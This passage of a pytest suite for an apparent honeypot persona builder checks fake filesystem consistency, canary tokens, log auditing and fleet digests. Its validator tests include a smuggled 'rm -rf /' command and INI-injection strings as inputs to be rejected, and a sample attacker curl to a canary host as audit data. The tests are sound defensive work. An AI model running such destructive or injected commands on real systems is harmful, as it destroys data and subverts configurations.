    assert stat.S_IMODE(secure[A_MODE]) == 0o600
    gcc = vfs_get(tree, "/proc/driver/nvidia/version")[A_CONTENTS]
    assert b"Red Hat" in gcc and b"Ubuntu" not in gcc

    passwd = {f[0]: f for f in (ln.split(":") for ln in _text(rt, "honeyfs/etc/passwd").splitlines())}
    port = profile["services"]["ollama"]["port"]
    row = next(ln for ln in _text(rt, "honeyfs/proc/net/tcp").splitlines() if f":{port:04X} " in ln)
    assert row.split()[7] == passwd["ollama"][2]


@pytest.mark.parametrize("os_profile", ["ubuntu-22.04", "ubuntu-24.04", "debian-12", "rocky-9"])
def test_uids_and_gids_never_collide(os_profile: str) -> None:  # N2
    spec = _spec("dgx-h100-8x", os_profile=os_profile)
    spec.services.ollama.enabled = True
    files = generate_decoys(resolve_profile(spec), [], FIXED_NOW, {})
    passwd = [ln.split(":") for ln in files["etc/passwd"].decode().splitlines()]
    group = [ln.split(":") for ln in files["etc/group"].decode().splitlines()]
    for ids in ([p[2] for p in passwd], [g[2] for g in group], [g[0] for g in group]):
        assert len(ids) == len(set(ids))
    assert {p[3] for p in passwd} <= {g[2] for g in group}


def test_runtime_dir_must_not_overlap_inputs(tmp_path: Path) -> None:  # N5
    repo, decoys = tmp_path / "repo", tmp_path / "decoys"
    (repo / "honeyfs").mkdir(parents=True)
    decoys.mkdir()
    for runtime in (repo, tmp_path, repo / "honeyfs", repo / "src" / "x", decoys, decoys / "rt"):
        with pytest.raises(ValueError, match="runtime directory"):
            compile_persona(_spec("linux-server-cpu"), repo, runtime, decoys_dir=decoys)
    assert (repo / "honeyfs").is_dir() and not any(decoys.iterdir())


@pytest.mark.parametrize(
    ("yaml_text", "message"),
    [
        ("hardwre: {}", "hardwre"),
        ("identity: {subnet_prefix: '10.256'}", "subnet_prefix"),
        ("identity: {subnet_prefix: 10.42}", "subnet_prefix"),
        ("hardware: {disk_gb: 0}", "disk_gb"),
        ("hardware: {ram_gb: '64'}", "ram_gb"),
        ("hardware: {bogus: 1}", "bogus"),
        ("identity: [a]", "mapping"),
        ("identity: {", "Invalid YAML"),
    ],
)
def test_invalid_persona_exits_2_without_traceback(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], yaml_text: str, message: str
) -> None:  # N6, N7
    persona = tmp_path / "p.yaml"
    persona.write_text(yaml_text + "\n", encoding="utf-8")
    assert cli_main(["build", "-c", str(persona), "-o", str(tmp_path / "rt")]) == 2
    err = capsys.readouterr().err
    assert err.startswith("error: ") and message in err
    assert not (tmp_path / "rt").exists()


def test_audit_reports_missing_inputs(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:  # N8
    log, canaries = tmp_path / "log.json", tmp_path / "canaries.json"
    log.write_text("{}\n", encoding="utf-8")
    canaries.write_text('{"tokens": {}}', encoding="utf-8")
    missing = tmp_path / "nope.json"
    assert cli_main(["audit", "--log", str(log), "--canaries", str(canaries)]) == 0
    for args in (["--log", str(log), str(missing), "--canaries", str(canaries)],
                 ["--log", str(log), "--canaries", str(missing)]):
        assert cli_main(["audit", *args]) == 1
        assert "nope.json" in capsys.readouterr().err


def test_verifier_catches_cross_surface_drift(rocky_gpu, tmp_path: Path) -> None:
    rt = tmp_path / "rt"
    shutil.copytree(rocky_gpu[0], rt)
    nfs = nfs_mount(rocky_gpu[1])

    def corrupt(rel: str, pattern: str, replacement: str) -> None:
        text, n = re.subn(pattern, replacement, _text(rt, rel), flags=re.M)
        assert n, f"{pattern!r} not found in {rel}"
        (rt / rel).write_text(text, encoding="utf-8")

    shutil.copy(REPO_ROOT / "txtcmds/usr/bin/lsblk", rt / "txtcmds/usr/bin/lsblk")
    corrupt("honeyfs/proc/cmdline", r"root=UUID=\S+", "root=UUID=0000")
    corrupt("honeyfs/proc/mounts", re.escape(nfs.source), "192.0.2.1:/export/x")
    corrupt("honeyfs/var/log/secure", r"SHA256:\S+", "SHA256:bogus")
    corrupt("honeyfs/proc/cpuinfo", r"0x2b0005c0", "0xa0011d5")
    corrupt("honeyfs/proc/meminfo", r"^MemFree:.*$", "MemFree: 1000001 kB")
    corrupt("txtcmds/usr/bin/ss", r":8000 ", ":8001 ")

    errors = "\n".join(verify_runtime(rt).errors)
    for needle in ("lsblk devices", "root UUID differs", "NFS mounts differ", "SHA256:bogus",
                   "microcode", "MemFree", "listeners differ"):
        assert needle in errors


@pytest.mark.parametrize(
    "bad",
    ["https://canary.example.net", "localhost", "a/b.com", "bad domain.net", "192.0.2.10", ("a" * 60 + ".") * 4 + "net"],
)
def test_canary_domain_validation_rejects_invalid_values(bad: str) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec.canary_domain = bad
    with pytest.raises(ValueError, match="canary_domain"):
        spec.validate()


def test_canary_domain_wires_per_seed_passive_callbacks(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_a.seed = "a" * 32
    spec_a.canary_domain = "canary.example.net"
    rt_a = tmp_path / "rt-a"
    prof_a = compile_persona(spec_a, REPO_ROOT, rt_a, tmp_path / "data-a")
    report = verify_runtime(rt_a)
    assert report.ok, report.errors
    assert any("canary.example.net" in msg for msg in report.passed)

    tag_a = prof_a["canaries"]["sensor_tag"]
    cb = prof_a["canaries"]["callback_hosts"]
    admin = prof_a["identity"]["admin_user"]
    admin_home = "root" if admin == "root" else f"home/{admin}"
    kube = (rt_a / "honeyfs" / admin_home / ".kube/config").read_text(encoding="utf-8")
    docker_cfg = (rt_a / "honeyfs" / admin_home / ".docker/config.json").read_text(encoding="utf-8")
    assert f"https://{cb['k8s']}:6443" in kube
    assert f"https://{cb['registry']}" in docker_cfg

    # `veneer audit` flags shell use of a callback host, but not mere mentions of the zone.
    log = tmp_path / "cowrie.json"
    log.write_text(
        json.dumps({"eventid": "cowrie.command.input", "input": f"curl -k https://{cb['k8s']}:6443/api"}) + "\n"
        + json.dumps({"eventid": "cowrie.command.input", "input": "dig canary.example.net"}) + "\n",
        encoding="utf-8",
    )
    hits = audit_logs([log], rt_a / "canaries.json").canary_hits
    assert [h["canary"] for h in hits] == ["callback_k8s"]

    spec_b = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_b.seed = "b" * 32
    spec_b.canary_domain = "canary.example.net"
    prof_b = resolve_profile(spec_b)
    assert prof_b["canaries"]["sensor_tag"] != tag_a


@pytest.mark.parametrize("depth", [1, 300])
def test_beacon_nested_chroot_collapses_linearly(depth: int) -> None:
    import importlib.util

    spec = importlib.util.spec_from_file_location("beacon_chroot", REPO_ROOT / "scripts" / "gpu_ai_beacon.py")
    assert spec and spec.loader
    beacon = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(beacon)
    beacon.state.reset()
    # Previously one re-parse per prefix: deep chains hit the synth deadline and printed nothing.
    assert beacon._synthesize_shell_reply("chroot / " * depth + "id -u") == "0\n"


# --- OCR batch 1/2 Medium findings ------------------------------------------------------


def _load_script(name: str):
    import importlib.util

    spec = importlib.util.spec_from_file_location(f"_veneer_{name}", REPO_ROOT / "scripts" / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_fixed_now_makes_time_derived_fields_deterministic(compiled_presets) -> None:
    from datetime import UTC, datetime

    spec = _spec("dgx-h100-8x", seed="det-now")
    a = resolve_profile(spec, now=FIXED_NOW)
    b = resolve_profile(spec, now=datetime.fromtimestamp(FIXED_NOW, UTC))
    assert a["os"]["fs_ctime"] == b["os"]["fs_ctime"] < FIXED_NOW
    assert a["services"]["vllm"]["model_created"] == b["services"]["vllm"]["model_created"]
    # compile_persona threads its `now` into resolve_profile.
    _rt, prof = compiled_presets["dgx-h100-8x"]
    spec2 = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec2.seed = "dgx-h100-8x-fixed-seed-0000000000"[:32]
    assert prof["os"]["fs_ctime"] == resolve_profile(spec2, now=FIXED_NOW)["os"]["fs_ctime"]


@pytest.mark.parametrize("os_profile", ["ubuntu-22.04", "ubuntu-24.04", "debian-12", "rocky-9"])
def test_meminfo_has_full_consistent_kernel_key_set(os_profile: str) -> None:
    text = render_meminfo(resolve_profile(_spec("dgx-h100-8x", os_profile=os_profile)))
    lines = text.splitlines()
    assert 45 <= len(lines) <= 56
    mem = {k: int(v) for k, v in re.findall(r"^([\w()]+):\s+(\d+)", text, re.M)}
    for key in ("Active(anon)", "Dirty", "Writeback", "AnonPages", "Mapped", "Shmem", "Slab",
                "SReclaimable", "SUnreclaim", "KernelStack", "PageTables", "CommitLimit",
                "Committed_AS", "VmallocTotal", "HugePages_Total", "Hugepagesize", "DirectMap4k"):
        assert key in mem, key
    assert mem["Active"] == mem["Active(anon)"] + mem["Active(file)"]
    assert mem["Inactive"] == mem["Inactive(anon)"] + mem["Inactive(file)"]
    assert mem["Slab"] == mem["SReclaimable"] + mem["SUnreclaim"]
    assert mem["Active(anon)"] + mem["Inactive(anon)"] == mem["AnonPages"] + mem["Shmem"]
    assert mem["MemFree"] <= mem["MemAvailable"] <= mem["MemTotal"]
    assert mem["Mlocked"] <= mem["Unevictable"]


@pytest.mark.parametrize(
    ("field", "value"),
    [
        ("domain", "corp.internal\n[output_jsonlog]"),
        ("domain", "Bad_Domain"),
        ("timezone", "UTC\r\nenabled = false"),
        ("timezone", "Not/AZone"),
        ("internal_ip", "10.1.2.300"),
        ("internal_ip", "10.1.2.3\x00"),
        ("bastion_ip", "bastion"),
        ("bastion_ip2", "::1"),
    ],
)
def test_schema_rejects_bad_identity_and_ini_injection(field: str, value: str) -> None:
    spec = _spec("linux-server-cpu")
    setattr(spec.identity, field, value)
    with pytest.raises(ValueError):
        spec.validate()


def test_schema_rejects_control_chars_anywhere_and_ip_outside_subnet() -> None:
    spec = _spec("linux-server-cpu")
    spec.hardware.cpu.model = "Xeon\n[honeypot]\nhostname = x"
    with pytest.raises(ValueError, match="control characters"):
        spec.validate()
    spec = _spec("linux-server-cpu")
    spec.identity.subnet_prefix, spec.identity.internal_ip = "10.42", "10.43.1.5"
    with pytest.raises(ValueError, match="outside subnet_prefix"):
        spec.validate()
    spec.identity.internal_ip, spec.identity.timezone, spec.identity.domain = (
        "10.42.1.5", "Europe/Berlin", "corp.internal")
    spec.validate()


def test_missing_base_pickle_and_repo_root_fail_loudly(tmp_path: Path, monkeypatch) -> None:
    import veneer.cli as cli

    fake = tmp_path / "fake-repo"
    (fake / "presets").mkdir(parents=True)
    (fake / "honeyfs").mkdir()
    with pytest.raises(ValueError, match="base virtual filesystem"):
        compile_persona(_spec("linux-server-cpu"), fake, tmp_path / "rt", tmp_path / "data")
    assert not (tmp_path / "rt" / "profile.json").exists()

    monkeypatch.setattr(cli, "__file__", str(tmp_path / "a" / "b" / "c" / "cli.py"))
    monkeypatch.chdir(tmp_path)
    with pytest.raises(ValueError, match="cannot locate the Veneer repository"):
        cli._repo_root()
    assert cli_main(["presets"]) == 2


def test_fleet_digest_redaction_is_boundary_aware() -> None:
    redact = _load_script("fleet_digest")._redact
    text = "10.0.0.1 10.0.0.12 110.0.0.1 ip=10.0.0.1. sensor-1 sensor-10 mysensor-1 127.0.0.1"
    out = redact(text, {"10.0.0.1", "sensor-1", "127.0.0.1"})
    assert out == ("[REDACTED] 10.0.0.12 110.0.0.1 ip=[REDACTED]. [REDACTED] sensor-10 "
                   "mysensor-1 127.0.0.1")


def test_triage_admin_port_and_download_dir(monkeypatch) -> None:
    triage = _load_script("triage_captures")
    monkeypatch.delenv("VENEER_ADMIN_SSH_PORT", raising=False)
    monkeypatch.setenv("VENEER_SSH_PORT", "2222")
    assert triage._admin_port() == "2222"
    monkeypatch.setenv("VENEER_ADMIN_SSH_PORT", "22022")
    assert triage._admin_port() == "22022"
    # SSH captures (both layouts) and the beacon's docker-load captures are scanned by default.
    assert ("DOWNLOAD_DIRS = ['/opt/veneer/data/downloads', '/opt/veneer/data/ssh/downloads', "
            "'/opt/veneer/data/beacon/downloads']") in triage.REMOTE_SCRIPT
    assert "DOWNLOAD_DIRS = [\"/x/'q\"]" in triage.remote_script("/x/'q")
    assert triage.download_dirs_from_env("") == list(triage.DEFAULT_DOWNLOAD_DIRS)
    assert triage.download_dirs_from_env(" /a , /b ") == ["/a", "/b"]
    assert "DOWNLOAD_DIRS = ['/a', '/b']" in triage.remote_script(["/a", "/b"])
    for bad in ("relative/dir", "/tmp/x\nPY\nrm -rf /", ["/ok", "rel"], []):
        with pytest.raises(ValueError):
            triage.remote_script(bad)



# --------------------------------------------------------------------------
# Single source of truth: facts.json, persona.sqlite, parity gate
# --------------------------------------------------------------------------


def _walk_pickle(node: list, path: str = "/"):
    yield path, node
    if node[A_TYPE] == T_DIR:
        for child in node[A_CONTENTS]:
            yield from _walk_pickle(child, path.rstrip("/") + "/" + str(child[0]))


def test_persona_sqlite_round_trips_fs_pickle_lazily(compiled_presets) -> None:
    import sqlite3

    from veneer.runtime.vfs_sqlite import SQLiteVFS

    rt, prof = compiled_presets["gpu-infer-a100-4x"]
    tree = load_fs_pickle(rt / "fs.pickle")
    nodes = dict(_walk_pickle(tree))
    with SQLiteVFS(rt / "persona.sqlite") as vfs:
        assert vfs.node_count() == len(nodes)
        for vpath in ("/etc/passwd", "/etc/hosts", "/proc/meminfo", "/dev/nvidia0", "/root"):
            want = nodes[vpath]
            got = vfs.get_node(vpath)
            assert got is not None, vpath
            assert (got.type, got.mode, got.uid, got.gid, got.size, got.ctime) == (
                want[A_TYPE], want[A_MODE], want[2], want[A_GID], want[4], want[A_CTIME]), vpath
            if want[A_TYPE] == T_FILE:
                assert vfs.read_file(vpath) == want[A_CONTENTS]
        assert vfs.read_file("/etc/hostname") == (prof["identity"]["hostname"] + "\n").encode()
        assert vfs.read_file("/etc/hostname", max_bytes=3) == prof["identity"]["hostname"][:3].encode()
        assert [n.name for n in vfs.listdir("/etc")] == sorted(str(c[0]) for c in nodes["/etc"][A_CONTENTS])
        assert vfs.isdir("/proc/driver/nvidia/gpus") and not vfs.isdir("/etc/passwd")
        assert vfs.read_file("/etc") is None and vfs.read_file("/nope") is None
        assert not vfs.exists("/etc/passwd/x") and vfs.get_node("/no/such") is None
        # Symlinks resolve inside the virtual tree (/dev/stdin -> /proc/self/fd/0 is dangling).
        link = vfs.get_node("/dev/rtc")
        assert link is not None and link.is_link and vfs.get_node("/dev/rtc", follow=True).name == "rtc0"
        assert vfs.get_node("/dev/stdin", follow=True) is None
        # The connection is read-only: nothing can be written through a reader.
        with pytest.raises(sqlite3.OperationalError):
            vfs._conn.execute("DELETE FROM nodes")
    conn = sqlite3.connect(rt / "persona.sqlite")
    try:
        ddl = " ".join(r[0] for r in conn.execute("SELECT sql FROM sqlite_master WHERE type='table'"))
    finally:
        conn.close()
    assert ddl.count("WITHOUT ROWID") == 2 and "data BLOB" in ddl


def test_write_vfs_sqlite_skips_hostile_names(tmp_path: Path) -> None:
    from veneer.runtime.vfs_sqlite import SQLiteVFS, write_vfs_sqlite

    tree = ["/", T_DIR, 0, 0, 4096, 0o40755, 1, [
        ["etc", T_DIR, 0, 0, 4096, 0o40755, 1, [["x", T_FILE, 0, 0, 2, 0o100644, 1, b"hi", None, None]]],
        ["..", T_DIR, 0, 0, 4096, 0o40755, 1, []],
        ["a/b", T_FILE, 0, 0, 1, 0o100644, 1, b"z", None, None],
        ["meta", T_FILE, 0, 0, 99, 0o100644, 1, b"", None, None],  # size without contents
    ]]
    assert write_vfs_sqlite(tree, tmp_path / "v.sqlite") == 4
    with SQLiteVFS(tmp_path / "v.sqlite") as vfs:
        assert [n.name for n in vfs.listdir("/")] == ["etc", "meta"]
        assert vfs.read_file("/etc/x") == b"hi" and vfs.read_file("/etc/../etc/x") == b"hi"
        assert vfs.read_file("/meta") is None  # metadata-only entries never read as empty files
    (tmp_path / "junk.sqlite").write_bytes(b"not a database at all")
    with pytest.raises(ValueError):
        SQLiteVFS(tmp_path / "junk.sqlite")
    with pytest.raises(FileNotFoundError):
        SQLiteVFS(tmp_path / "missing.sqlite")


def test_identifiers_are_keyed_and_uptime_is_monotonic() -> None:
    import hashlib
    import hmac
    import uuid

    from veneer.runtime import facts

    assert facts.hmac_hex("s3cret", "boot_id") == hmac.new(b"s3cret", b"boot_id", hashlib.sha256).hexdigest()
    assert len(facts.hmac_hex("s", "x", 100)) == 100 and facts.hmac_hex("s", "x", 100)[:64] == facts.hmac_hex("s", "x")
    with pytest.raises(ValueError):
        facts.hmac_hex("", "boot_id")  # identifiers are never derived unkeyed

    bid = facts.boot_id("seed-a")
    parsed = uuid.UUID(bid)
    assert parsed.version == 4 and parsed.variant == uuid.RFC_4122 and str(parsed) == bid
    assert bid == facts.boot_id("seed-a") != facts.boot_id("seed-b")
    eid = facts.docker_engine_id("seed-a")
    assert re.fullmatch(r"[0-9A-F]{4}(?::[0-9A-F]{4}){11}", eid)
    assert eid != facts.docker_engine_id("seed-b")
    host = "dgx-h100-01"
    for unkeyed in (hashlib.md5(host.encode()).hexdigest(), hashlib.sha256(host.encode()).hexdigest()):
        assert unkeyed[:8] not in bid.replace("-", "") and unkeyed[:8].upper() not in eid.replace(":", "")

    start = 1000.0
    assert facts.uptime_seconds(500, now=start + 7.5, started=start) == 507.5
    assert facts.uptime_seconds(500, now=start + 3 * 86400, started=start) == 500 + 3 * 86400  # no daily wrap
    assert facts.uptime_seconds(500, now=start - 10, started=start) == 500  # never below the offset
    a = facts.uptime_seconds(42)
    assert facts.uptime_seconds(42) >= a >= 42


def test_compiled_facts_views_ports_env_and_ssh_cfg(compiled_presets) -> None:
    from veneer.runtime.facts import PersonaFacts, boot_id, docker_engine_id

    rt, prof = compiled_presets["gpu-infer-a100-4x"]
    full = PersonaFacts.load(rt / "facts.json")
    assert full == PersonaFacts.from_profile(prof) == PersonaFacts.load(rt / "profile.json")
    assert full.boot_id == boot_id(prof["seed"]) and full.docker_engine_id == docker_engine_id(prof["seed"])
    assert full.gpu_uuids == tuple(d["uuid"] for d in prof["hardware"]["gpu"]["devices"])
    assert full.boot_offset == prof["os"]["boot_offset"] and full.hostname == prof["identity"]["hostname"]

    ssh_view = json.loads((rt / "ssh" / "facts.json").read_text(encoding="utf-8"))
    beacon_view = json.loads((rt / "beacon" / "facts.json").read_text(encoding="utf-8"))
    assert ssh_view["role"] == "ssh" and beacon_view["role"] == "beacon"
    assert ssh_view["canaries"] == prof["canaries"] and set(ssh_view["ssh_host_keys"]) == {"rsa", "ecdsa", "ed25519"}
    assert "canaries" not in beacon_view and "ssh_host_keys" not in beacon_view
    blob = json.dumps(ssh_view)
    assert "PRIVATE KEY" not in blob and prof["canaries"]["aws_secret_key"] not in json.dumps(beacon_view)
    with pytest.raises(ValueError):  # identifiers must be the seed's
        PersonaFacts.from_dict({**beacon_view, "boot_id": boot_id("someone-else")})

    env = dict(line.split("=", 1) for line in (rt / "ports.env").read_text(encoding="utf-8").splitlines()
               if line and not line.startswith("#"))
    assert env == {
        "VENEER_SSH_PORT": str(prof["services"]["ssh"]["listen_port"]),
        "VENEER_BEACON_PORTS": ",".join(map(str, prof["services"]["beacon_ports"])),
        "VENEER_BEACON_ENABLED": "true" if prof["services"]["beacon_ports"] else "false",
    }
    cfg = (rt / "ssh.cfg").read_text(encoding="utf-8")
    assert "contents_path" not in cfg  # fs.pickle / persona.sqlite embed every honeyfs file
    assert f"filesystem = {(rt / 'fs.pickle').resolve().as_posix()}" in cfg


def test_verify_parity_passes_and_catches_drift(compiled_presets, tmp_path: Path) -> None:
    from veneer.beacon import state as beacon_state
    from veneer.verifier import verify_parity

    src, prof = compiled_presets["gpu-infer-a100-4x"]
    rt = tmp_path / "rt"
    shutil.copytree(src, rt)
    before = (beacon_state._PROFILE, beacon_state._HOST_FS_SQLITE, beacon_state._HONEYFS_ROOT)
    from veneer.runtime.vfs_sqlite import SQLiteVFS

    caller_db = SQLiteVFS(src / "persona.sqlite")
    beacon_state._HOST_FS_DB = caller_db
    try:
        assert verify_parity(rt) == []
        assert beacon_state._HOST_FS_DB is caller_db and caller_db.exists("/etc/hosts")  # still open
    finally:
        beacon_state._HOST_FS_DB = None
        caller_db.close()
    assert verify_runtime(rt).ok
    # Verification never leaves the in-process beacon pointed at the checked runtime.
    assert before == (beacon_state._PROFILE, beacon_state._HOST_FS_SQLITE, beacon_state._HONEYFS_ROOT)

    hosts = rt / "honeyfs" / "etc" / "hosts"
    original = hosts.read_bytes()
    hosts.write_bytes(original.replace(prof["identity"]["hostname"].encode(), b"dgx-h100-01"))
    assert any("honeyfs /etc/hosts differs from persona.sqlite" in p for p in verify_parity(rt))
    hosts.write_bytes(original)

    view_path = rt / "beacon" / "facts.json"
    view = json.loads(view_path.read_text(encoding="utf-8"))
    view_path.write_text(json.dumps({**view, "canaries": {"vllm_api_key": "x"}}), encoding="utf-8")
    assert any("exposes canaries" in p for p in verify_parity(rt))
    view["hardware"]["gpu_uuids"] = view["hardware"]["gpu_uuids"][:2]
    view["hardware"]["gpu_count"] = 2
    view_path.write_text(json.dumps(view), encoding="utf-8")
    assert any("beacon/facts.json differs" in p for p in verify_parity(rt))
    view_path.write_text(json.dumps({**view, "boot_id": "00000000-0000-4000-8000-000000000000"}), encoding="utf-8")
    assert any("facts do not load" in p for p in verify_parity(rt))

    (rt / "persona.sqlite").unlink()
    assert verify_parity(rt) == ["missing compiled artifact(s): persona.sqlite"]
    report = verify_runtime(rt)
    assert not report.ok and any(e.startswith("Parity drift:") for e in report.errors)


def test_cli_beacon_and_emu_delegate(monkeypatch) -> None:
    import types

    import veneer.beacon.server as beacon_server
    import veneer.cli as cli

    seen: dict[str, list[str]] = {}
    monkeypatch.setattr(beacon_server, "main", lambda argv=None: seen.setdefault("beacon", argv) and 0)
    assert cli_main(["beacon", "--profile-file", "runtime/profile.json", "--ports", "9400"]) == 0
    assert seen["beacon"] == ["--profile-file", "runtime/profile.json", "--ports", "9400"]

    fake = types.SimpleNamespace(main=lambda: seen.setdefault("emu", list(sys.argv)) and None)
    monkeypatch.setattr(cli, "_load_elf_emu", lambda: fake)
    argv_before = list(sys.argv)
    assert cli_main(["emu", "--socket", "/run/veneer/emu.sock"]) == 0
    assert seen["emu"] == ["elf_emu_daemon", "--socket", "/run/veneer/emu.sock"]
    assert sys.argv == argv_before


def test_fleet_digest_resumes_from_inode_offset_watermarks(tmp_path: Path) -> None:
    digest = _load_script("fleet_digest")
    log_dir = tmp_path / "log"
    log_dir.mkdir()
    beacon_log = log_dir / "beacon.jsonl"
    cowrie_log = log_dir / "cowrie.json"

    def beacon_ev(n: int, ts: str = "2026-12-01T00:00:00.000000Z") -> bytes:
        return b"".join(
            json.dumps({"timestamp": ts, "src_ip": f"198.51.100.{i % 200 + 1}", "service": "dcgm_9400",
                        "path": "/metrics"}).encode() + b"\n" for i in range(n))

    def cowrie_ev(n: int) -> bytes:
        return b"".join(
            json.dumps({"timestamp": "2026-12-01T00:00:00.000000Z", "eventid": "cowrie.login.failed",
                        "src_ip": "203.0.113.9"}).encode() + b"\n" for _ in range(n))

    beacon_log.write_bytes(beacon_ev(5))
    cowrie_log.write_bytes(cowrie_ev(3))
    opts = {"log_dir": str(log_dir), "services": []}
    since = "2020-01-01T00:00:00"

    def run(offsets):
        _name, res = digest._query_local("n1", since, ["127.0.0.1"], [], opts, offsets)
        assert "error" not in res, res
        return res

    def offset(res: dict, path: Path) -> int:
        # Keys are the sensor's own path spelling (the remote side joins with "/").
        return next(v[1] for k, v in res["offsets"].items() if Path(k) == path)

    first = run({})
    assert (first["beacon"]["total"], first["ssh"]["failed"]) == (5, 3)
    offs = first["offsets"]
    assert offset(first, beacon_log) == beacon_log.stat().st_size
    assert offset(first, cowrie_log) == cowrie_log.stat().st_size

    # New lines plus a half-written one: only complete new lines count; the partial waits.
    with beacon_log.open("ab") as f:
        f.write(beacon_ev(2) + b'{"timestamp": "2026-12-01T00:00:01')
    with cowrie_log.open("ab") as f:
        f.write(cowrie_ev(1))
    second = run(offs)
    assert (second["beacon"]["total"], second["ssh"]["failed"]) == (2, 1)
    assert offset(second, beacon_log) < beacon_log.stat().st_size
    # Events past the run's cutoff are left for later: the watermark stops before them.
    with beacon_log.open("ab") as f:
        f.write(b'", "src_ip": "198.51.100.7"}\n' + beacon_ev(1, ts="2999-01-01T00:00:00.000000Z"))
    third = run(second["offsets"])
    assert third["beacon"]["total"] == 1
    assert offset(third, beacon_log) < beacon_log.stat().st_size

    # Without watermarks (e.g. --since 24h) every log is parsed from byte 0 again.
    assert run(None)["beacon"]["total"] == 8

    # Rotation: a new file at the same path (new inode) restarts at byte 0; the renamed old
    # file resumes from its inode's watermark instead of being re-parsed.
    rotated = log_dir / "beacon.jsonl.1"
    beacon_log.replace(rotated)
    beacon_log.write_bytes(beacon_ev(4))
    fourth = run(third["offsets"])
    assert fourth["beacon"]["total"] == 4
    assert offset(fourth, beacon_log) == beacon_log.stat().st_size
    assert offset(fourth, rotated) == rotated.stat().st_size - len(beacon_ev(1))

    # A truncated log (offset beyond its size) is re-read from the start.
    cowrie_log.write_bytes(cowrie_ev(2))
    assert run(fourth["offsets"])["ssh"]["failed"] == 2


def test_fleet_digest_saves_offsets_in_state(tmp_path: Path) -> None:
    digest = _load_script("fleet_digest")
    state: dict = {}
    data = {"latest_ts": "2026-12-01T00:00:00", "offsets": {"/opt/veneer/data/log/beacon.jsonl": [7, 99]},
            "ssh": {"new_files": [], "logins": 0, "failed": 0, "elf_emus": []},
            "beacon": {"total": 0, "docker_loads": [], "canary_hits": []}}
    digest._save_state(tmp_path / "s.json", state, {"n1": data, "n2": {"error": "x"}}, set(), accumulate=True)
    saved = json.loads((tmp_path / "s.json").read_text(encoding="utf-8"))
    assert saved["offsets"] == {"n1": {"/opt/veneer/data/log/beacon.jsonl": [7, 99]}}
    payload = json.loads(digest._remote_payload("x", [], [], {}, saved["offsets"]["n1"]))
    assert payload["use_offsets"] is True and payload["offsets"] == saved["offsets"]["n1"]
    assert json.loads(digest._remote_payload("x", [], [], {}))["use_offsets"] is False


@pytest.mark.parametrize("os_profile", ["ubuntu-22.04", "ubuntu-24.04", "rocky-9"])
def test_proc_sys_is_populated(os_profile: str) -> None:
    # Probes read these before ptrace injection, binfmt registration, or a
    # hostname cross-check; a missing /proc/sys is a tell no real host has.
    profile = resolve_profile(_spec("dgx-h100-8x", os_profile=os_profile))
    files = generate_decoys(profile, [], FIXED_NOW, {})
    assert files["proc/sys/fs/binfmt_misc/status"] == b"enabled\n"
    assert files["proc/sys/fs/binfmt_misc/register"] == b""
    ptrace = b"1\n" if os_profile.startswith("ubuntu") else b"0\n"
    assert files["proc/sys/kernel/yama/ptrace_scope"] == ptrace
    assert files["proc/sys/kernel/hostname"].decode().strip() == profile["identity"]["hostname"]
    assert files["proc/sys/kernel/osrelease"].decode().strip() == profile["os"]["kernel_version"]
    max_map = b"1048576\n" if os_profile == "ubuntu-24.04" else b"65530\n"
    assert files["proc/sys/vm/max_map_count"] == max_map


def test_fleet_digest_reads_the_split_log_layout(tmp_path: Path) -> None:
    # Since 0.2.0 the logs live in data/ssh/log and data/beacon/log; a digest still
    # configured with the old data/log must read them, not report an empty hour.
    digest = _load_script("fleet_digest")
    data = tmp_path / "data"
    (data / "ssh" / "log").mkdir(parents=True)
    (data / "beacon" / "log").mkdir(parents=True)
    ts = "2026-12-01T00:00:00.000000Z"
    (data / "ssh" / "log" / "cowrie.json").write_text("".join(
        json.dumps({"timestamp": ts, "eventid": "cowrie.login.failed", "src_ip": "203.0.113.9"}) + "\n"
        for _ in range(4)))
    (data / "beacon" / "log" / "beacon.jsonl").write_text("".join(
        json.dumps({"timestamp": ts, "src_ip": "198.51.100.7", "service": "ray_8265", "path": "/"}) + "\n"
        for _ in range(2)))
    for log_dir in (data / "log", data, data / "ssh" / "log"):
        _name, res = digest._query_local(
            "n1", "2020-01-01T00:00:00", ["127.0.0.1"], [], {"log_dir": log_dir.as_posix(), "services": []}, {})
        assert "error" not in res, res
        assert (res["ssh"]["failed"], res["beacon"]["total"]) == (4, 2), log_dir


def test_ssh_banner_draws_a_current_build_and_pins_reproduce_old_personas(monkeypatch: pytest.MonkeyPatch) -> None:
    """Fresh personas answer with a build the distro currently ships; a pinned
    banner keeps a running sensor's port-22 answer, and refreshing the build
    table moves nothing but the banner of an unpinned persona."""
    import dataclasses

    from veneer import entropy
    from veneer.os_versions import SSH_BUILDS

    for osp in ("ubuntu-22.04", "ubuntu-24.04", "debian-12"):
        builds = SSH_BUILDS[osp]
        assert len(builds) >= 2
        for seed in ("a" * 32, "b" * 32, "c" * 32):
            prof = resolve_profile(PersonaSpec(seed=seed, os_profile=osp), now=1_800_000_000)
            assert (prof["os"]["ssh_banner"], prof["os"]["ssh_version"]) in builds

    spec = PersonaSpec(seed="d" * 32, os_profile="ubuntu-22.04")
    before = resolve_profile(spec, now=1_800_000_000)
    monkeypatch.setitem(entropy.SSH_BUILDS, "ubuntu-22.04", (("SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.99", "OpenSSH_8.9p1 Ubuntu-3ubuntu0.99, OpenSSL 3.0.2 15 Mar 2022"),))
    after = resolve_profile(spec, now=1_800_000_000)
    assert after["os"]["ssh_banner"].endswith("0.99")
    for prof in (before, after):
        prof["os"].pop("ssh_banner")
        prof["os"].pop("ssh_version")
    assert before == after

    old = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10"
    pinned = resolve_profile(dataclasses.replace(spec, ssh_banner=old), now=1_800_000_000)
    assert pinned["os"]["ssh_banner"] == old
    assert pinned["os"]["ssh_version"] == "OpenSSH_8.9p1 Ubuntu-3ubuntu0.10, OpenSSL 3.0.2 15 Mar 2022"


def test_pinned_ssh_banner_must_belong_to_the_os(tmp_path: Path) -> None:
    good = tmp_path / "good.yaml"
